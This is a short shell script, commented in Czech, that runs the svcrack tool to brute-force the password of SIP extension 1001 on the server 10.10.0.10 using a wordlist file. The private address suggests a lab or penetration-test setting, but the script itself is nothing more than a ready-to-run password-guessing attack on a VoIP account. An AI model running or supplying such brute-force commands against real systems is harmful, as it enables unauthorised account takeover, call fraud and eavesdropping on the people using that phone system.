#!/bin/sh
# Brute-force hesla k uctu 1001
TARGET=10.10.0.10
svcrack -u 1001 -d /scripts/wordlist.txt $TARGET
